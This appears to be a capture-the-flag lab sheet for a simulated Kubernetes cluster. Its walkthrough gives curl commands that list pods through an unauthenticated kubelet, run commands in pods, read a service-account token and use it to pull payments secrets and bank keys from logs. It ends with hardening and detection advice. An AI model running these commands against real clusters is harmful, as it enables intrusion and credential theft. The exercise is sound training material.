# Anonymous Kubelet API and Secret Exposure

**Track:** Web · **Level:** 11 · **Time:** 90 minutes · **Difficulty:** advanced

## Scenario

Trailline runs its payments platform on a small Kubernetes cluster. A review of
the node configuration shows the kubelet has anonymous authentication enabled
and authorization mode `AlwaysAllow`. Payments API pods run with service
accounts that can read secrets in their own namespace.

You are answering a security review question: if an attacker reaches the node
network from a compromised database server, what can they do with the kubelet
API alone? Enumerate pods, execute a command inside a pod, take its
service-account token, and read a payments secret and a settlement pod log.
Recover the assessment token and document how to close the path.

This is a safe, simulated target. The kubelet, pods, and cluster API are
emulated in the lab container with fictional training data.

## Your objectives

- Enumerate pods through an unauthenticated kubelet API.
- Run a command in a pod through the kubelet `/run` endpoint.
- Steal a service-account token from a pod and use it against the Kubernetes API.
- Read a payments secret and pod logs exposing bank key material.
- Recommend kubelet authentication and authorization, NetworkPolicy, RBAC, and
  log-based detection.

## Background and approach

In production the kubelet listens on TCP 10250. When anonymous authentication
is enabled and authorization allows it, `GET /pods` lists every pod on the
node and `POST /run/<namespace>/<pod>/<container>?cmd=...` executes a command
inside a container. That turns a foothold on any network-reachable host into
cluster access.

The lab exposes a single host on port 8080 that emulates the kubelet, the
cluster secrets API, and pod logs. The API rejects anonymous secret requests
with `401`; pod tokens are accepted as `Authorization: Bearer <token>`.

## Walkthrough

### Step 1: List pods without credentials

```bash
curl -s http://k8s02-kubelet.lab:8080/pods
```

The JSON list includes `kyc-docs-5c45b567b7-klvf9`, `mizanpay-api-6d9f7c8b5-x2k4`,
and `settlement-engine-29943015-jrp7r`, with their namespaces, containers, and
service accounts.

### Step 2: Run a command inside a pod

```bash
curl -s -X POST \
  'http://k8s02-kubelet.lab:8080/run/kyc/kyc-docs-5c45b567b7-klvf9/kyc?cmd=id'
```

The output shows `uid=10001(app)`. Try `cmd=cat /srv/kyc/CUS-100007/passport.txt`
to see sensitive customer files.

### Step 3: Steal the pod's service-account token

```bash
curl -s -X POST \
  'http://k8s02-kubelet.lab:8080/run/payments/mizanpay-api-6d9f7c8b5-x2k4/api?cmd=cat%20/var/run/secrets/kubernetes.io/serviceaccount/token'
```

The response is the `sa-mizanpay-api-...` token.

### Step 4: Read a payments secret

First confirm the API refuses anonymous access, then use the token:

```bash
curl -s -o /dev/null -w '%{http_code}\n' \
  http://k8s02-kubelet.lab:8080/api/v1/namespaces/payments/secrets

curl -s -H 'Authorization: Bearer <token>' \
  http://k8s02-kubelet.lab:8080/api/v1/namespaces/payments/secrets/mizanpay-db
```

The secret contains the assessment token (`OCR{...}`) next to the database
connection details.

### Step 5: Review pod logs and the audit trail

```bash
curl -s http://k8s02-kubelet.lab:8080/logs/pods/settlement-engine-29943015-jrp7r
curl -s http://k8s02-kubelet.lab:8080/logs/incident
```

The settlement pod log exposes `BANK_GATEWAY_KEY` and `BANK_HSM_SIGNING_KEY`.
The incident log shows the kubelet `/pods` and `/run` requests and the secret
read that a defender would correlate.

## Defensive takeaways and detection

- **Turn off anonymous access:** run the kubelet with `--anonymous-auth=false`
  and `--authorization-mode=Webhook`, so every request is authenticated and
  authorized.
- **Restrict the port:** allow TCP 10250 only from the control plane using a
  host firewall or NetworkPolicy; it should not be reachable from workload or
  database segments.
- **Reduce token and secret exposure:** give service accounts the narrowest
  RBAC roles, use short-lived audience-bound tokens, and keep secrets out of
  environment variables and pod logs.
- **Detect the pattern:** alert on `/run/` requests to kubelet port 10250 from
  unexpected hosts, repeated secret list or get calls, and pod log requests for
  settlement or payment workloads.

## Report questions

1. Which request proved the kubelet accepted commands without credentials, and
   what did it allow on the pod?
2. How did the stolen service-account token expand access beyond the pod, and
   which scope was too broad?
3. What does the evidence not prove about which pods or secrets were read before
   this session?
4. Which three kubelet and Kubernetes settings would have blocked this path?
5. What audit or detection signal would you record before escalating?

## Submit the flag

Enter the `OCR{...}` value recovered from the payments secret into the exercise
flag box. Also submit your incident note and one detection rule for kubelet
`/run/` requests and one for secret enumeration.
